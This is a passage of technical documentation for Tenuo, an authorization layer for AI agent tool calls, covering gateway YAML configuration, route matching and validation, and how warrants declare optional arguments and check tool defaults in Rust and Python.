def query_db(query: str, table: str = "users"): ...
```

**Extraction failures block authorization** (fail closed). If `inspect.signature().bind()` raises `TypeError`, the call is denied and an audit event is logged.

---

## Gateway Configuration Reference

The gateway configuration file defines how the Tenuo authorizer maps HTTP requests to tools and extracts constraint values.

### Basic Structure

```yaml
version: "1"

settings:
  warrant_header: "X-Tenuo-Warrant"
  pop_header: "X-Tenuo-PoP"
  clock_tolerance_secs: 30
  trusted_roots:
    - "f32e74b5b8569dc288db0109b7ec0d8eb3b4e5be7b07c647171d53fd31e7391f"

tools:
  tool_name:
    description: "Human-readable description"
    constraints:
      field_name:
        from: path|query|header|body|literal
        path: "json.path.to.value"
        required: true|false
        type: string|integer|float|boolean

routes:
  - pattern: "/api/v1/{param}/{action}"
    method: ["GET", "POST"]
    tool: "tool_name"
```

### Settings

| Field | Type | Default | Description |
|-------|------|---------|-------------|
| `warrant_header` | string | `X-Tenuo-Warrant` | HTTP header containing base64-encoded warrant or WarrantStack |
| `pop_header` | string | `X-Tenuo-PoP` | HTTP header containing base64-encoded PoP signature |
| `clock_tolerance_secs` | int | `30` | Future-issued timestamp tolerance; expiry is strict |
| `trusted_roots` | list | `[]` | Hex-encoded public keys of trusted control planes |
| `debug_mode` | bool | `false` | Enable detailed deny reasons in response headers |

> **Security Warning**: Never enable `debug_mode` in production. It exposes internal authorization details that could help attackers understand your security model.

### Routes

Routes map HTTP requests to tools:

```yaml
routes:
  - pattern: "/api/v1/clusters/{cluster}/scale"
    method: ["POST"]
    tool: "scale_cluster"

  - pattern: "/api/v1/files/{path}"
    method: ["GET", "POST", "DELETE"]
    tool: "manage_files"

  - pattern: "/api/v1/admin/{action}"
    method: ["POST"]
    tool: "admin_action"
    constraints:
      admin_key:
        from: header
        path: "X-Admin-Key"
        required: true
```

Patterns use `{param}` placeholders. Method list can be empty to match any method.

### Performance

Route matching uses O(log n) radix tree (matchit), method matching uses O(1) bitmask, and constraint extraction uses pre-compiled paths.

### Validation

The authorizer validates configuration on startup:

```bash
$ tenuo-authorizer serve --config gateway.yaml

# Validation errors:
# - routes[2]: Tool 'undefined_tool' is not defined
# - tools.read_file.constraints.path: Body extraction requires a path
```

---

## See Also

- [Explorer Playground](https://tenuo.ai/explorer/): Test constraints interactively
- [AI Agent Patterns](./ai-agents): P-LLM/Q-LLM, prompt injection defense
- [API Reference](./api-reference): Full constraint API and CLI reference
- [Security](./security): How constraints fit into the security model
- [LangGraph Integration](./langgraph): Using constraints with LangGraph
- [Enforcement Architecture](./enforcement): Deployment models and proxy configurations


## Optional arguments

A constraint normally requires its argument to be present. Use
`ConstraintSet::insert_optional` when omission is allowed but a supplied value
must still satisfy a constraint:

```rust
use tenuo::{ConstraintSet, Range};

let mut args = ConstraintSet::new();
args.insert_optional("head", Range::max(200.0)?);
// {} and {"head": 200} pass; {"head": 201} and {"head": null} fail.
# Ok::<(), tenuo::Error>(())
```

In Python, name the optional arguments with the reserved `_optional` key when you
add a capability. Each name must have a constraint in the same call:

```python
from tenuo import Range, Subpath, Warrant

warrant = (
    Warrant.mint_builder()
    .holder(agent_public_key)
    .ttl(600)
    .capability("read_file", path=Subpath("/data"), head=Range(None, 200), _optional=["head"])
    .mint(issuer_key)
)
# {"path": "/data/a"} and {"path": "/data/a", "head": 200} pass.
# {"path": "/data/a", "head": 201} and {"path": "/data/a", "head": None} fail.
```

A YAML template writes the same thing as `head: {optional: ..200}`.

`is_optional("head")` reports the presence rule. Calling `insert` for the same
field makes it required again. `get` and `iter` expose value constraints; use
`is_optional` as well when inspecting presence rules. Collecting value constraints
into a new set creates required arguments.

Optionality does not permit undeclared arguments. During delegation, an optional
argument may become required, but a required argument cannot become optional.
The value constraint must still narrow. A child may leave an optional argument
out only when it admits no undeclared arguments (it is not empty and does not
set `allow_unknown`); the child then refuses that argument. A child may declare
an argument its parent does not only when the parent admits undeclared
arguments.
Unsupported optional parent predicates cannot confer authority through
delegation, including when a child makes the argument required.

Omission is distinct from explicit null. The engine checks the arguments it is
given; it does not resolve tool defaults. The Python adapters do. When a call
leaves out an optional argument and the tool has its own default for it, the
adapter checks that default against the constraint as if the caller had sent
it:

```python
# Warrant: export allows limit 1..200 and lets a call leave it out.
def export(table: str, limit: int = 50): ...         # {"table": "orders"} runs with 50
def export_all(table: str, limit: int = 100000): ... # {"table": "orders"} is refused
```

The refusal names the argument and the default, and the caller can send a value
the warrant allows. A default of `None` counts as left out. When an adapter
detects a default it cannot read, such as a declared default factory, it refuses
the omitted argument until the call sends a value. This applies to FastAPI query
parameters, FastMCP tools,
the MCP client, A2A skills, Temporal activities, AutoGen, LangChain, LangGraph,
CrewAI, OpenAI and Google ADK; `@guard` checks every default of the function it
wraps. For signed inbound calls, keep the original arguments for proof of
possession, approval hashes and receipts; pass known defaults through the
adapter's separate `defaults` option where supported. Adding a default to the
signed arguments after signing changes the request.

### Defaults at remote enforcement points

An optional declaration signs a presence rule and a value constraint. It does
**not** sign a default value, and it does not mean the verifier knows what an
omitted argument will do. This is the shipped alternative to the
`Optional(constraint, default=X)` proposal in
[issue #770](https://github.com/tenuo-ai/tenuo/issues/770); no default is embedded
in the warrant or preserved by attenuation.

Default checks need information from the destination's function, schema, or a
server-owned default map. A remote tool can omit its default from its schema,
or apply one inside its implementation. Without that information the verifier
sees an absent optional argument and accepts its omission; it cannot detect or
check the hidden default. This differs from a *detected* unreadable default,
which the Python adapters refuse. A Python `None` default also stays absent for
this check; explicit null in a signed optional argument is still checked as a
value.

For an argument whose effective value matters to authorization, such as a
Kubernetes namespace, use one of these deployment choices:

- Keep the argument **required** in the warrant and have the caller send and
  sign the intended value. This works when an intermediary cannot inspect or
  rewrite the destination's defaults.
- At the receiving enforcement point, supply trusted defaults that match the
  handler's actual behavior, and check them before invoking it. A proxy's
  assumed default or a schema from an untrusted destination does not establish
  what will execute. The SDK's `defaults` check does not itself insert values
  into the forwarded arguments.

Closed-world checking still rejects caller-supplied undeclared arguments. It
neither constrains hidden server behavior nor makes `_allow_unknown` necessary
for a declared optional argument. Keep `allow_unknown` disabled unless the
issuer deliberately permits additional arguments.

### Verifier compatibility

Optional declarations still require verifier support for the entire value
constraint. Unknown types, including those inside composite constraints, and
CEL constraints on builds without CEL support are rejected even when omitted.

Rust and Python can declare optional arguments; the TypeScript authoring helpers
do not yet expose them. CBOR stores a sorted `optional_fields`
array alongside `constraints`, omitted when empty. Existing required-only
encodings remain unchanged. Strict older decoders reject the new member; older
permissive decoders treat the arguments as required. Upgrade verifiers before
issuing warrants that depend on omission being accepted.

Python and TypeScript receivers preserve supplied values for optional fields
throughout the presented chain, including explicit nulls and nulls inside lists.
Required-only fields retain the SDK's existing null normalization. In Python,
`warrant.optional_fields(tool)` reports the signed presence declarations for the
effective tool entry, using the same exact-tool precedence and wildcard fallback
as authorization. For issuer warrants, it reports optional constraint bounds only
when the tool is issuable, including wildcard issuance.
